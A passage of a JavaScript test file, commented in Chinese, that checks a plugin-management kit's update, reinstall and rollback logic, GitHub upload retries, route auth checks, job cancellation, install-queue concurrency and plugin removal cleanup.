    assert(upR.ok === false, '失败时 ok 要为 false')
    assert(fs.readFileSync(manifestFile, 'utf8') === dirty, '失败时 package.json 要回到调用前那份，不能被 CLI 改坏')
    fs.writeFileSync(manifestFile, original)

    // ③ CLI 直接失败：ok 为 false，且要给失败清单
    process.env.DSH_MODPACK_STUB_MODE = 'fail'
    const dirC = mkProfile('fail', '1.0.0')
    const upC = await updatePlugins({ profileDir: dirC, profile: 'tmp-c', config: {}, targets: [{ name: 'dsh-x', latestVersion: '2.0.0' }] })
    assert(upC.ok === false, 'CLI 失败时不能报成功')
    assert(upC.results[0].ok === false, '要记下这一个插件失败')
    assert(readInstalled(dirC) === '1.0.0', '失败时不能动到已装版本')

    // ④ 重装：装到指定版本要核验；版本没动要如实说
    process.env.DSH_MODPACK_STUB_MODE = 'bump'
    const dirD = mkProfile('reinstall', '1.0.0')
    const re = await reinstallPlugin({ profileDir: dirD, profile: 'tmp-d', name: 'dsh-x', version: '2.0.0', config: {} })
    assert(re.verified === true, '重装到 2.0.0 要核验通过，实际 ' + JSON.stringify(re.toVersion))
    assert(readInstalled(dirD) === '2.0.0', '重装后磁盘版本要是 2.0.0')

    process.env.DSH_MODPACK_STUB_MODE = 'same'
    const dirE = mkProfile('reinstall-same', '1.5.0')
    const re2 = await reinstallPlugin({ profileDir: dirE, profile: 'tmp-e', name: 'dsh-x', version: '2.0.0', config: {} })
    assert(re2.verified === false, '重装没换成目标版本时要报 verified=false')
    assert(String(re2.note || '').includes('版本没变'), '说明里要写清「版本没变」')

    // ⑤ 装的过程中 CLI 失败时，重装要把原来的版本装回去（回滚）
    process.env.DSH_MODPACK_STUB_MODE = 'fail'
    const dirF = mkProfile('rollback', '1.2.0')
    let rollbackError = ''
    try {
      await reinstallPlugin({ profileDir: dirF, profile: 'tmp-f', name: 'dsh-x', version: '2.0.0', config: {} })
    } catch (error) {
      rollbackError = String((error && error.message) || error)
    }
    assert(rollbackError.length > 0, '安装失败要抛错，别静默成功')
    assert(readInstalled(dirF) === '1.2.0', '失败后要把原来的 1.2.0 装回来，实际 ' + readInstalled(dirF))
  } finally {
    if (oldStub === undefined) delete process.env.DSH_MODPACK_CLI_STUB
    else process.env.DSH_MODPACK_CLI_STUB = oldStub
    if (oldMode === undefined) delete process.env.DSH_MODPACK_STUB_MODE
    else process.env.DSH_MODPACK_STUB_MODE = oldMode
  }
}

{
  // GitHub 上传链路：失败分类、重试等待、响应头解析、幂等与默认分支
  const gh = await import('../lib/github.mjs')
  const h403 = { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(Math.floor(Date.now() / 1000) + 1) }
  assertEqual(gh.isRetryableStatus(0, {}), true, '断网（status 0）要重试')
  assertEqual(gh.isRetryableStatus(502, {}), true, '网关错误要重试')
  assertEqual(gh.isRetryableStatus(429, {}), true, '429 要重试')
  assertEqual(gh.isRetryableStatus(403, h403), true, '额度用完的 403 要重试')
  assertEqual(gh.isRetryableStatus(403, { 'x-ratelimit-remaining': '9' }), false, '还有额度的 403（权限不够）不该重试')
  assertEqual(gh.isRetryableStatus(404, {}), false, '404 不重试')
  assertEqual(gh.retryDelayMs({ 'retry-after': '2' }, 0), 2000, 'retry-after 优先')
  assert(gh.retryDelayMs({}, 3) <= 8000, '退避不超过 8 秒上限')
  const headers = gh.parseHeaders('HTTP/2 403\r\nX-RateLimit-Remaining: 0\r\nX-OAuth-Scopes: repo, workflow\r\n\r\n')
  assertEqual(headers['x-ratelimit-remaining'], '0', '响应头键统一小写')
  assertEqual(headers['x-oauth-scopes'], 'repo, workflow', '能读到 token 权限')
  assert(gh.describeFailure(401, 'Bad credentials', {}).includes('重新生成'), '401 要提示换 token')
  assert(gh.describeFailure(403, 'nope', { 'x-oauth-scopes': 'gist' }).includes('gist'), '403 要把权限带出来')
  const src = fs.readFileSync(new URL('../lib/github.mjs', import.meta.url), 'utf8')
  assertEqual(src.includes('export async function withRetry'), true, '要有统一重试')
  assertEqual(src.includes('state=open&head='), true, 'PR 已存在时要能找回来（幂等）')
  assertEqual(src.includes('const baseName = await defaultBranch(token, catalog)'), true, '基线分支要读仓库默认分支')
  assertEqual(src.includes('&label='), true, '资产要带 label')
  const worker = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assertEqual(worker.includes('user.writable === false'), true, '上传前要检查 token 写权限')
}

test('宿主契约：路由声明 auth:required 并校验 owner，旧 connection 接口不再出现', () => {
  const src = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(src.includes("auth: 'required'"), '路由要显式声明 auth: required')
  assert(src.includes("principal.kind !== 'owner'"), '要校验 peer.principal.kind === owner')
  assert(!src.includes('isTrusted'), '依赖 connection.isTrusted 的旧接口已移除')
  assert(!src.includes('requestRejection'), '依赖 connection.requestRejection 的旧接口已移除')
  const client = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(!client.includes('settings.plugins.tab'), '被宿主移除的 settings.plugins.tab 不应再注册')
  const pkg = JSON.parse(fs.readFileSync(new URL('../package.json', import.meta.url), 'utf8'))
  assertEqual(pkg.engines.dsh, '^0.3.0-rc.2', 'engines.dsh 要声明支持范围')
})

{
  // 宿主 pluginManager 路径：更新走 updateBundle；重装走 removeBundle + installBundle，失败回滚
  const { updatePlugins, reinstallPlugin, removePlugin } = await import('../lib/plugin-manager.mjs')
  const mk = (tag, version) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dshmp-manager-' + tag + '-'))
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
      name: 'tmp-profile',
      dependencies: { 'dsh-x': '^' + version },
      dsh: { profile: { bundles: ['dsh-x'] } },
    }, null, 2))
    fs.mkdirSync(path.join(dir, 'node_modules', 'dsh-x'), { recursive: true })
    fs.writeFileSync(path.join(dir, 'node_modules', 'dsh-x', 'package.json'), JSON.stringify({ name: 'dsh-x', version }, null, 2))
    return dir
  }
  const setVer = (dir, version) => {
    fs.writeFileSync(path.join(dir, 'node_modules', 'dsh-x', 'package.json'), JSON.stringify({ name: 'dsh-x', version }, null, 2))
  }
  const readVer = (dir) => JSON.parse(fs.readFileSync(path.join(dir, 'node_modules', 'dsh-x', 'package.json'), 'utf8')).version

  // 更新成功：走宿主 updateBundle，不再走 CLI
  const dirU = mk('update', '1.0.0')
  const callsU = []
  const managerOk = {
    async updateBundle(name, version) {
      callsU.push(name + '@' + version)
      setVer(dirU, version)
      return { from: '1.0.0', to: version, step: 'install', result: { application: 'applied' } }
    },
    async removeBundle() { return { application: 'applied' } },
    async installBundle() { return { application: 'applied' } },
  }
  const upM = await updatePlugins({ profileDir: dirU, profile: 'tmp-m', config: {}, manager: managerOk, targets: [{ name: 'dsh-x', latestVersion: '2.0.0' }] })
  assert(upM.ok === true, '宿主更新要成功')
  assertEqual(callsU, ['dsh-x@2.0.0'], '应该调用宿主 updateBundle')
  assertEqual(upM.results[0].via, 'manager', '结果里要标出 via: manager')
  assertEqual(readVer(dirU), '2.0.0', '磁盘版本要更新到 2.0.0')

  // 更新失败：报告宿主错误，不擅自动磁盘
  const dirUF = mk('update-fail', '1.0.0')
  const managerFail = {
    async updateBundle() { return { from: '1.0.0', to: '2.0.0', step: 'check', result: { application: 'failed', error: { code: 'incompatible-version', diagnostic: '与运行中的 DSH 不兼容' } } } },
    async removeBundle() { return { application: 'applied' } },
    async installBundle() { return { application: 'applied' } },
  }
  const upMF = await updatePlugins({ profileDir: dirUF, profile: 'tmp-mf', config: {}, manager: managerFail, targets: [{ name: 'dsh-x', latestVersion: '2.0.0' }] })
  assert(upMF.ok === false, '宿主拒绝更新时 ok 要为 false')
  assert(String(upMF.results[0].error).includes('不兼容'), '要把宿主的 diagnostic 带出来')
  assertEqual(readVer(dirUF), '1.0.0', '失败时原版本不动')

  // 重装成功：必须先 remove 再 install（HMR 下 install 已装包会失败）
  const dirR = mk('reinstall', '1.0.0')
  const callsR = []
  const managerR = {
    async updateBundle() { return { result: { application: 'applied' } } },
    async removeBundle() { callsR.push('remove'); return { application: 'applied' } },
    async installBundle(spec) { callsR.push('install:' + spec); setVer(dirR, '2.0.0'); return { application: 'applied' } },
  }
  const reM = await reinstallPlugin({ profileDir: dirR, profile: 'tmp-r', name: 'dsh-x', version: '2.0.0', config: {}, manager: managerR })
  assertEqual(callsR, ['remove', 'install:dsh-x@2.0.0'], '重装应先 removeBundle 再 installBundle')
  assertEqual(reM.verified, true, '重装后要核对磁盘版本')
  assertEqual(readVer(dirR), '2.0.0', '磁盘版本要是 2.0.0')

  // 重装失败：要把原版本装回去
  const dirRF = mk('reinstall-fail', '1.2.0')
  const callsRF = []
  const managerRF = {
    async updateBundle() { return { result: { application: 'applied' } } },
    async removeBundle() { callsRF.push('remove'); return { application: 'applied' } },
    async installBundle(spec) {
      callsRF.push('install:' + spec)
      if (spec.endsWith('@2.0.0')) return { application: 'failed', error: { code: 'install-failed', diagnostic: 'boom' } }
      setVer(dirRF, '1.2.0')
      return { application: 'applied' }
    },
  }
  let reErr = ''
  try {
    await reinstallPlugin({ profileDir: dirRF, profile: 'tmp-rf', name: 'dsh-x', version: '2.0.0', config: {}, manager: managerRF })
  } catch (error) {
    reErr = String((error && error.message) || error)
  }
  assert(reErr.length > 0, '安装失败要抛错')
  assertEqual(callsRF, ['remove', 'install:dsh-x@2.0.0', 'install:dsh-x@1.2.0'], '失败后要回滚装回原版本')
  assertEqual(readVer(dirRF), '1.2.0', '回滚后磁盘版本应为 1.2.0')

  // 删除插件：卸载本体 + 清理依赖/包列表/配置补丁/市场状态；保护自己和子包
  const dirD = mk('remove', '1.0.0')
  fs.writeFileSync(path.join(dirD, 'package.json'), JSON.stringify({
    name: 'tmp-profile',
    dependencies: { 'dsh-x': '^1.0.0', 'dsh-keep': '^1.0.0' },
    dsh: { profile: { bundles: ['dsh-x', 'dsh-keep'] } },
  }, null, 2))
  fs.writeFileSync(path.join(dirD, 'cordis.patch.yml'), [
    '- id: dsh-x',
    "  name: '@deepseek-ai/dsh-x'",
    '  disabled: true',
    '- id: dsh-keep',
    "  name: '@deepseek-ai/dsh-keep'",
    '  disabled: true',
    '',
  ].join('\n'))
  fs.mkdirSync(path.join(dirD, '.dsh-market'), { recursive: true })
  fs.writeFileSync(path.join(dirD, '.dsh-market', 'state.json'), JSON.stringify({
    disabled: ['dsh-x', 'dsh-keep'],
    groups: { g1: ['dsh-x', 'dsh-keep'] },
    installTimes: { 'dsh-x': 1, 'dsh-keep': 2 },
  }, null, 2))
  const callsD = []
  const managerD = {
    async removeBundle(name) {
      callsD.push(name)
      fs.rmSync(path.join(dirD, 'node_modules', 'dsh-x'), { recursive: true, force: true })
      return { application: 'applied' }
    },
  }
  const rmD = await removePlugin({ profileDir: dirD, profile: 'tmp-d', name: 'dsh-x', config: {}, manager: managerD })
  assert(rmD.ok === true && rmD.deleted === true, '删除插件要成功并标记已删')
  assertEqual(callsD, ['dsh-x'], '优先走宿主 removeBundle 卸载')
  assert(!fs.existsSync(path.join(dirD, 'node_modules', 'dsh-x')), '插件目录要被删掉')
  const pkgD = JSON.parse(fs.readFileSync(path.join(dirD, 'package.json'), 'utf8'))
  assert(!pkgD.dependencies['dsh-x'] && pkgD.dependencies['dsh-keep'], '只清掉被删插件的依赖登记')
  assert(!pkgD.dsh.profile.bundles.includes('dsh-x') && pkgD.dsh.profile.bundles.includes('dsh-keep'), '只清掉被删插件的包列表')
  const patchD = fs.readFileSync(path.join(dirD, 'cordis.patch.yml'), 'utf8')
  assert(!patchD.includes('dsh-x') && patchD.includes('dsh-keep'), '只清掉被删插件的配置补丁条目')
  const stD = JSON.parse(fs.readFileSync(path.join(dirD, '.dsh-market', 'state.json'), 'utf8'))
  assert(!stD.disabled.includes('dsh-x') && stD.disabled.includes('dsh-keep'), '市场停用名清单只移除被删插件')
  assert(!stD.installTimes['dsh-x'] && stD.installTimes['dsh-keep'] === 2, '安装时间只移除被删插件')
  let rmSelf = ''
  try {
    await removePlugin({ profileDir: dirD, profile: 'tmp-d', name: 'dsh-modpack-kit', config: {}, manager: managerD })
  } catch (error) {
    rmSelf = String((error && error.message) || error)
  }
  assert(rmSelf.includes('整合包工坊'), '不允许删除整合包工坊自身')
  const pmSrc = fs.readFileSync(new URL('../lib/plugin-manager.mjs', import.meta.url), 'utf8')
  assert(pmSrc.includes('item.isDirect === false'), '子包不能单独删除，要先删父插件')
}

// —— 进程取消：真正跑一个永不结束的假 CLI，取消要当场杀进程并立刻返回 ——
{
  const { runDshPlugin } = await import('../lib/profile.mjs')
  const tmp = tmpDir('cancel')
  const sleeper = path.join(tmp, 'sleep-stub.cjs')
  fs.writeFileSync(sleeper, "setTimeout(() => {}, 60000)\n")
  const oldStub = process.env.DSH_MODPACK_CLI_STUB
  process.env.DSH_MODPACK_CLI_STUB = sleeper
  const started = Date.now()
  let caught = null
  try {
    await runDshPlugin('tmp-cancel', ['add', 'dsh-x@1.0.0'], {
      timeoutMs: 10000,
      isCancelled: () => Date.now() - started > 150,
    })
  } catch (error) {
    caught = error
  } finally {
    if (oldStub === undefined) delete process.env.DSH_MODPACK_CLI_STUB
    else process.env.DSH_MODPACK_CLI_STUB = oldStub
    fs.rmSync(tmp, { recursive: true, force: true })
  }
  assert(caught && caught.name === 'JobCancelled', '取消要抛 JobCancelled，不能等进程自然结束')
  assert(Date.now() - started < 3000, '取消后要立刻返回（不能卡到 10 秒超时）')
  results.push(['ok', '进程取消：runDshPlugin 取消当场结束并抛 JobCancelled', ''])
}

// —— 任务状态机：/jobs/cancel 对 running 立刻标 cancelled；单个更新不卸载、不拦截停用插件 ——
{
  const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(idx.includes("if (job.status === 'running') {") && idx.includes("job.status = 'cancelled'"), '/jobs/cancel 对 running 要立刻标 cancelled')
  assert(!idx.includes("note = '正在停止…'"), '取消后不能一直停在「正在停止…」')
  assert(idx.includes("if (!item.hasUpdate || item.installSpec || item.isDirect === false) continue"), '显式点名的停用插件也要能更新（选择条件里不拦 enabled）')
  const mgr = fs.readFileSync(new URL('../lib/plugin-manager.mjs', import.meta.url), 'utf8')
  assert(mgr.includes('isCancelled') && mgr.includes("error.name === 'JobCancelled'"), '更新/重装循环要响应取消')
  const client = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(client.includes('const startUpdateOne = async (item) => {'), '行内更新要走单独的更新通道')
  assert(client.includes('startUpdateOne(item)'), '行内「更新」按钮要调 startUpdateOne，不再弹重装/自定义配置')
  assert(!client.includes('openAsk(item, "latest")'), '行内更新不能再打开重装/手选版本弹窗')
  results.push(['ok', '任务状态机：取消立刻生效，行内更新不卸载、停用插件也能单独更新', ''])
}

// —— 并发任务：下载/安装走单独单通道，其它任务和启停等立即操作不排队 ——
{
  const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(idx.includes("const lane = options && options.lane"), '任务要带并行/安装通道标记')
  assert(idx.includes("kind === 'install' || kind === 'reinstall' ? 'install' : 'parallel'"), '安装与重装默认进安装通道，其它任务默认并行')
  assert(idx.includes("createJob('update', '一键更新 ' + targets.length + ' 个插件', { lane: 'install' })"), '一键更新属于下载安装通道，要排队')
  assert(idx.includes('const installLane = { active: null, queue: [] }'), '要有安装通道的单并发队列')
  assert(idx.includes('const runInInstallLane = async (job, action) => {'), '要有统一的安装通道封装')
  assert(idx.includes('if (job.queued) return'), '排队中的任务不能被误判为卡住')
  assert(idx.includes('queued: Boolean(job.queued)'), '前端要能看到任务排队状态')
  assert(idx.includes('cancelQueuedInstall(job)'), '取消排队中的安装任务要立刻摘除')
  assert(idx.includes('await runInInstallLane(null, () => performInstall(body, null))'), '同步安装也要受安装通道限制')
  assert(idx.includes('runInInstallLane(null, () => fixPeerDependencies'), '补齐前置依赖也要受安装通道限制')
  assert(idx.includes('await runInInstallLane(null, () => manager.installBundle(wanted'), '社区插件安装要受安装通道限制')
  assert(idx.includes("await runInInstallLane(null, () => runDshPlugin(profile, ['add', wanted]"), '插件命令行安装要受安装通道限制')
  const toggleStart = idx.indexOf("route('/dsh-modpack-kit/api/plugins/toggle'")
  const toggleEnd = idx.indexOf("route('/dsh-modpack-kit/api/plugins/reveal'", toggleStart)
  assert(toggleStart > 0 && toggleEnd > toggleStart, '要能定位启停路由')
  assert(!idx.slice(toggleStart, toggleEnd).includes('runInInstallLane'), '启停路由不能进安装队列，要立刻执行')
  assert(cli.includes('const [pending, setPending] = useState(() => ({}))'), '行内动作要按插件分别记进行中')
  assert(cli.includes('const markPending = (key, on) =>'), '要有按 key 维护的 pending 状态')
  assert(cli.includes('disabled: Boolean(pending["update:" + item.name])'), '行内更新只锁自己这张卡')
  assert(cli.includes('disabled: Boolean(pending["reinstall:" + item.name])'), '行内重装只锁自己这张卡')
  assert(cli.includes('disabled: Boolean(pending["toggle:" + item.name])'), '行内启用/禁用只锁自己这张卡')
  assert(cli.includes('const [bulk, setBulk] = useState({})'), '分组开关进度要按组分别维护')
  assert(cli.includes('disabled: Boolean(pending["group:" + key])'), '分组开关只锁自己这一组')
  assert(!cli.includes('disabled: busy !== "", title: "更新到插件市场最新版本'), '行内按钮不能再被全局 busy 堵住')
  assert(cli.includes('job.queued ? "排队中"'), '悬浮窗要显示排队中')
  results.push(['ok', '并发任务：只有下载/安装单通道排队，启停/更新等立即操作不互相阻塞', ''])
}

test('插件管理：每行可删除插件，页面右上可统一查看插件目录', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  const server = fs.readFileSync(path.join(root, 'index.js'), 'utf8')
  const manager = fs.readFileSync(path.join(root, 'lib', 'plugin-manager.mjs'), 'utf8')
  assert(cli.includes('actionBtn("删除"'), '每行操作要有删除按钮')
  assert(!cli.includes('actionBtn("目录"'), '每行不再保留单独的打开目录按钮')
  assert(cli.includes('"查看插件目录"'), '页面右上要有统一的查看插件目录入口')
  assert(cli.includes('h(PluginManagerPanel, { key: "manager-" + gen, status, dirBtn })'), '查看插件目录入口要交给插件管理面板')
  assert(cli.includes('props.dirBtn') && cli.includes('marginLeft: "auto", display: "flex"'), '查看插件目录要放在插件管理页签行最右边')
  assert(!cli.includes('treeBtn, dirBtn, recallBtn'), '工具栏里不再保留查看插件目录按钮')
  assert(cli.includes('api("/plugins/reveal-root"'), '统一目录入口要调后端接口')
  assert(cli.includes('withAgentConfirm((extra) => api("/plugins/remove"'), '删除有 agent 在跑时要先确认')
  assert(server.includes("route('/dsh-modpack-kit/api/plugins/reveal-root'"), '要有统一查看插件目录路由')
  assert(server.includes("route('/dsh-modpack-kit/api/plugins/remove'"), '要有删除插件路由')
  assert(server.includes("blockedByAgents(res, body, '删除插件')"), '删除路由要拦正在运行的 agent')
  assert(server.includes("createJob('remove'") && server.includes("{ lane: 'install' }"), '删除任务要单独记 kind 并走安装通道')
  assert(manager.includes('export function revealPluginsRoot') && manager.includes('export async function removePlugin'), '插件管理库要导出统一目录与删除实现')
})

for (const [state, name, detail] of results) {
  if (state === 'ok') console.log('ok   ' + name)
  else console.log('FAIL ' + name + '\n' + detail)
}

console.log('\n' + (results.length - failed) + '/' + results.length + ' 通过')
process.exitCode = failed === 0 ? 0 : 1
